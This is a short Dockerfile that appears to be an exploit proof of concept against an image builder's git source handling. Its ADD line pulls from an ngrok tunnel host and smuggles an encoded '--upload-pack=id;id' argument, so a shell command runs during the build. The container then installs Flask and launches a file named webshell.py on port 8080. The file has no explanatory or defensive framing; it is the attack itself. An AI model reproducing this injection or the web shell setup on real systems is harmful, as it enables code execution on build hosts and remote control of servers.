FROM ubuntu:latest

WORKDIR /app

ADD https://feee-2001-b07-ae5-e9c0-5e9d-13a2-bc22-6fdb.ngrok-free.app/fake.git#%5cx2d%5cx2dupload-pack=id;id# /test1
RUN apt-get update -y && apt-get install -y python3 python3-pip iproute2
RUN pip install flask --break-system-packages

EXPOSE 8080
CMD ["python3", "webshell.py"]
